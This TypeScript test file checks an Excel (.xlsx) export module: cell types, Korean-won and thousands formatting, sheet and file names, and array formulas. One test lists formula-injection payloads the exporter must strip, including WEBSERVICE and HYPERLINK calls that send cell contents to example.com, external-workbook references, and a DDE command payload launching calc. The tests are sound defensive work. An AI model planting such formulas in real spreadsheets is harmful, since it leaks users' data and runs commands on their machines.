import { strFromU8, unzipSync } from 'fflate';
import { expect, it } from 'vitest';
import type { Cell } from './artifactDraft';
import { excelFile, excelTable } from './artifactExcel';
import { exportFileName } from './exportFile';
import { excelFormula } from './sheet/excelFormula';
import { seenSheet } from './sheet/seenSheet';
import type { SheetContent } from './sheet/sheetCells';

const open = (title: string, grid: Parameters<typeof excelFile>[1]) => {
  const files = unzipSync(excelFile(title, grid));
  const xml = (name: string) => {
    const page = new DOMParser().parseFromString(strFromU8(files[name]), 'application/xml');
    expect(page.querySelector('parsererror')).toBeNull();
    return page;
  };
  const cells = Array.from(xml('xl/worksheets/sheet1.xml').querySelectorAll('c')).map(cell => [
    cell.getAttribute('r'),
    cell.getAttribute('t') ?? 'n',
    cell.textContent,
  ]);
  return { cells, sheet: xml('xl/workbook.xml').querySelector('sheet')?.getAttribute('name') };
};

it('writes numbers as numbers, text as text and leaves empty cells out', () => {
  const { cells } = open('매출', {
    columns: ['지역', '금액'],
    rows: [
      ['서울 & <부산>', -1200.5],
      ['=1+1', null],
      ['007', true],
    ],
  });
  expect(cells).toEqual([
    ['A1', 'inlineStr', '지역'],
    ['B1', 'inlineStr', '금액'],
    ['A2', 'inlineStr', '서울 & <부산>'],
    ['B2', 'n', '-1200.5'],
    ['A3', 'inlineStr', '=1+1'],
    ['A4', 'inlineStr', '007'],
    ['B4', 'b', '1'],
  ]);
});

it('writes formulas with what they come to, and only those that were calculated', () => {
  const rows = [
    ['1.50', '=SUM(A2:A3)'],
    ['007', '=IFS(A2>1,"IFS(1)",TRUE,"<b>")'],
    ['2026-01-05', '=WEBSERVICE("https://example.com/"&A2)'],
    [null, '=1/0'],
    [null, '=DATE(2026,12,31)'],
    [null, '=B9'],
  ];
  const values = [
    ['1.50', 1.5],
    ['007', 'IFS(1)'],
    [null, { error: '#NAME?' }],
    [null, { error: '#DIV/0!' }],
    [null, '2026-12-31'],
    [null, { error: '#CIRC!' }],
  ];
  const files = unzipSync(excelFile('x', { columns: ['a', 'b'], rows }, values));
  const sheet = new DOMParser().parseFromString(strFromU8(files['xl/worksheets/sheet1.xml']), 'application/xml');
  const cells = Array.from(sheet.querySelectorAll('c')).slice(2);
  const parts = cells.map(cell => ['f', 'v', 'is'].map(name => cell.querySelector(name)?.textContent ?? null));
  expect(parts).toEqual([
    [null, '1.5', null],
    ['SUM(A2:A3)', '1.5', null],
    [null, null, '007'],
    ['_xlfn.IFS(A2>1,"IFS(1)",TRUE,"<b>")', 'IFS(1)', null],
    [null, '46027', null],
    [null, '#NAME?', null],
    ['1/0', '#DIV/0!', null],
    ['DATE(2026,12,31)', '2026-12-31', null],
    [null, '#VALUE!', null],
  ]);
});

it('stays a readable file with characters XML or Excel would misread, and past column Z', () => {
  const { cells } = open('x', {
    columns: Array.from({ length: 28 }, (_, i) => `c${i}`),
    rows: [['a\u0000b_x0041_', '_x004\u00011_']],
  });
  expect(cells[27][0]).toBe('AB1');
  expect(cells[28][2]).toBe('ab_x005F_x0041_');
  expect(cells[29][2]).toBe('_x005F_x0041_');
});

it('shows every digit of a long whole number', () => {
  const files = unzipSync(excelFile('x', { columns: ['주문 번호'], rows: [[123456789012], [1200], [0.5]] }));
  const read = (name: string) => new DOMParser().parseFromString(strFromU8(files[name]), 'application/xml');
  const formats = Array.from(read('xl/styles.xml').querySelectorAll('cellXfs > xf')).map(xf => xf.getAttribute('numFmtId'));
  const cells = Array.from(read('xl/worksheets/sheet1.xml').querySelectorAll('c')).slice(1);
  // 1 is Excel's built-in "0": a whole number with all its digits.
  expect(cells.map(cell => formats[Number(cell.getAttribute('s'))])).toEqual(['1', null, null]);
});

it('writes a comma at every thousand where the sheet shows one', () => {
  const columns = ['부서', '금액 (원)', '비중 (%)', '연도', '사번'];
  const rows: Cell[][] = [
    ['영업팀', 1240000, 11, 2026, 10234],
    ['개발팀', 386000.5, 3.4, 2027, 10235],
    ['합계', '=SUM(B2:B3)', 14.4, 2027, 10236],
  ];
  const values = [rows[0], rows[1], ['합계', 1626000.5, 14.4, 2027, 10236]];
  const files = unzipSync(excelFile('x', { columns, rows }, values));
  const read = (name: string) => new DOMParser().parseFromString(strFromU8(files[name]), 'application/xml');
  const styles = read('xl/styles.xml');
  const looks = Array.from(styles.querySelectorAll('cellXfs > xf'));
  expect(Number(styles.querySelector('cellXfs').getAttribute('count'))).toBe(looks.length);
  expect(Number(styles.querySelector('numFmts').getAttribute('count'))).toBe(styles.querySelectorAll('numFmt').length);
  const formatOf = (at: string) => {
    const cell = read('xl/worksheets/sheet1.xml').querySelector(`c[r="${at}"]`);
    const id = looks[Number(cell.getAttribute('s'))].getAttribute('numFmtId');
    return styles.querySelector(`numFmt[numFmtId="${id}"]`)?.getAttribute('formatCode') ?? id;
  };
  // 3 is Excel's built-in "#,##0".
  expect(['B2', 'B3', 'B4'].map(formatOf)).toEqual(['3', '#,##0.0###########', '#,##0.0###']);
  expect(['C2', 'C3', 'D2', 'E2'].map(formatOf)).toEqual([null, null, null, null]);
});

it.each([
  [
    'the notes stand in the column of the amounts',
    ['금액', '부서'],
    [
      [1240000, 'a'],
      [386000, 'b'],
      [52000, 'c'],
    ],
    [0, 1],
    ['3', '3'],
  ],
  [
    'only what reads as a year is left',
    ['부서', '금액'],
    [
      ['a', 2000],
      ['b', 1240000],
    ],
    [0],
    ['3'],
  ],
  [
    'the one text of the column is filtered out',
    ['부서', '금액'],
    [
      ['a', 1500],
      ['b', '미정'],
    ],
    [0],
    [null],
  ],
])('keeps the commas as on screen when %s', (_, columns, rows: Cell[][], places, formats) => {
  const seen = seenSheet({ columns, rows } as SheetContent, rows, places, ['거른 내용입니다']);
  const files = unzipSync(excelFile('x', seen, seen.values, seen.live, seen.amounts));
  const read = (name: string) => new DOMParser().parseFromString(strFromU8(files[name]), 'application/xml');
  const looks = Array.from(read('xl/styles.xml').querySelectorAll('cellXfs > xf'));
  const numbers = Array.from(read('xl/worksheets/sheet1.xml').querySelectorAll('c')).filter(cell => !cell.getAttribute('t'));
  expect(numbers.map(cell => looks[Number(cell.getAttribute('s'))].getAttribute('numFmtId'))).toEqual(formats);
});

it('gives the sheet a name Excel accepts', () => {
  const name = (title: string) => open(title, { columns: ['a'], rows: [] }).sheet;
  expect(name('2026/12: [매출] "표"?')).toBe('2026 12   매출  "표"');
  expect(name('가'.repeat(40))).toHaveLength(31);
  expect(name('???')).toBe('Sheet1');
  expect(name('History')).toBe('Sheet1');
  expect(name("'인용'")).toBe('인용');
});

it('names the file after the title', () => {
  expect(exportFileName('12월: 매출/환불', 'xlsx')).toBe('12월  매출 환불.xlsx');
  expect(exportFileName('///', 'xlsx')).toBe('artifact.xlsx');
});

it('gives the values of a chart, and nothing for a document', () => {
  const content = { chartType: 'bar', labels: ['1월', '2월'], series: [{ name: '매출', data: [3, 5] }] };
  expect(excelTable({ kind: 'chart', content }, '구분')).toEqual({
    columns: ['구분', '매출'],
    rows: [
      ['1월', 3],
      ['2월', 5],
    ],
  });
  expect(excelTable({ kind: 'document', content: { markdown: '# a' } }, '구분')).toBeNull();
});

it('keeps the currency of an amount that a total counts, and names every newer function in full', () => {
  const rows = [
    ['₩3,000'],
    ['1,200.5원'],
    ['=SUM(A2:A3)'],
    ['=NORM.DIST(1,0,1,TRUE)'],
    ['=NETWORKDAYS.INTL(1,2)'],
    ['=COUNTIF(A2:A3,">=2026. 1. 5")'],
  ];
  const files = unzipSync(excelFile('x', { columns: ['a'], rows }, [...rows.slice(0, 2), [4200.5], [0.84], [2], [0]]));
  const read = (name: string) => new DOMParser().parseFromString(strFromU8(files[name]), 'text/xml');
  const styles = read('xl/styles.xml');
  const looks = Array.from(styles.querySelectorAll('cellXfs > xf'));
  const formatOf = (cell: Element) =>
    styles
      .querySelector(`numFmt[numFmtId="${looks[Number(cell.getAttribute('s'))].getAttribute('numFmtId')}"]`)
      ?.getAttribute('formatCode');
  const cells = Array.from(read('xl/worksheets/sheet1.xml').querySelectorAll('c')).slice(1);
  expect(cells.slice(0, 2).map(cell => [cell.textContent, formatOf(cell)])).toEqual([
    ['3000', '"₩"#,##0'],
    ['1200.5', '#,##0.00##"원"'],
  ]);
  expect(looks).toHaveLength(Number(styles.querySelector('cellXfs')?.getAttribute('count')));
  expect(cells.slice(3).map(cell => cell.querySelector('f')?.textContent)).toEqual([
    '_xlfn.NORM.DIST(1,0,1,TRUE)',
    'NETWORKDAYS.INTL(1,2)',
    'COUNTIF(A2:A3,">=46027")',
  ]);
});

it('keeps a formula out of the file when Excel would run what was not run here', () => {
  const kept = (formula: string) => excelFormula(formula);
  const unsafe = [
    '=IFERROR(WEBSERVICE("https://example.com/"&A2),0)',
    '=IFERROR(webservice ("https://example.com/"&A2),0)',
    '=IFERROR(_xlfn.WEBSERVICE("https://example.com/"&A2),0)',
    '=IFERROR(1+FOO(1),0)',
    '=IFERROR(함수(1),0)',
    '=HYPERLINK("https://example.com/"&A2,"x")',
    "=IFERROR('https://example.com/[a.xlsx]S'!A1,0)",
    '=IFERROR([1]S!A1,0)',
    "=IFERROR(cmd|'/c calc'!A0,0)",
  ];
  expect(unsafe.map(kept)).toEqual(unsafe.map(() => null));
  expect(kept('=if(A2="WEBSERVICE(!)",sum (A2:A3),#REF!)')).toBe('IF(A2="WEBSERVICE(!)",SUM(A2:A3),#REF!)');
  expect(kept('=(A2+1)*(A3-2)')).toBe('(A2+1)*(A3-2)');
});

it('puts a value alone where a formula may not go in, and never reads it as a formula', () => {
  const rows = [['=A3'], ['=A3'], ['=A3'], ['=A3'], ['=A3']];
  const values = [['=1+1'], [''], ['2026-01-05'], [true], [{ error: '#SPILL!' }]];
  const live = rows.map(() => [false]);
  const files = unzipSync(excelFile('x', { columns: ['a'], rows }, values, live));
  const sheet = new DOMParser().parseFromString(strFromU8(files['xl/worksheets/sheet1.xml']), 'application/xml');
  const cells = Array.from(sheet.querySelectorAll('c')).slice(1);
  expect(cells.map(cell => [cell.getAttribute('t'), cell.querySelector('f'), cell.textContent])).toEqual([
    ['str', null, '=1+1'],
    ['str', null, ''],
    [null, null, '46027'],
    ['b', null, '1'],
    ['e', null, '#VALUE!'],
  ]);
});

it('tells Excel which formulas work on a range cell by cell', () => {
  const formulas = {
    '=SUM(B2:B4)': false,
    '=IFERROR(C2/SUM(B$2:B$4),0)': false,
    '=SUMIF(A2:A4,"b",B2:B4)': false,
    '=VLOOKUP(A2,A$2:C$4,3,FALSE)': false,
    '=A2&"(B2:B4*2)"': false,
    '=B3*C3/SUM(B$2:B$4*C$2:C$4)': true,
    '=SUM(IF(A2:A4="b",B2:B4,0))': true,
    '=SUM(COUNTIF(A2:A4,A2:A4))': true,
    '=SUM(ROUND(B2:B4,0))': true,
    '=SUM(SEQUENCE(3)*2)': true,
  };
  const rows = Object.keys(formulas).map(formula => [formula]);
  const files = unzipSync(
    excelFile(
      'x',
      { columns: ['a'], rows },
      rows.map(() => [1]),
    ),
  );
  const sheet = new DOMParser().parseFromString(strFromU8(files['xl/worksheets/sheet1.xml']), 'application/xml');
  const arrays = Array.from(sheet.querySelectorAll('f')).map((f, index) => f.getAttribute('ref') === `A${index + 2}`);
  expect(arrays).toEqual(Object.values(formulas));
});

it('leaves a text that reads as a date a text', () => {
  const rows = [['=TEXT(MAX(B$2:B$3),"yyyy-mm-dd")'], ['=MAX(B$2:B$3)']];
  const values = [['2026-02-15'], ['2026-02-15']];
  const files = unzipSync(excelFile('x', { columns: ['a'], rows }, values, [[false], [false]]));
  const sheet = new DOMParser().parseFromString(strFromU8(files['xl/worksheets/sheet1.xml']), 'application/xml');
  const cells = Array.from(sheet.querySelectorAll('c')).slice(1);
  expect(cells.map(cell => cell.textContent)).toEqual(['2026-02-15', '46068']);
});
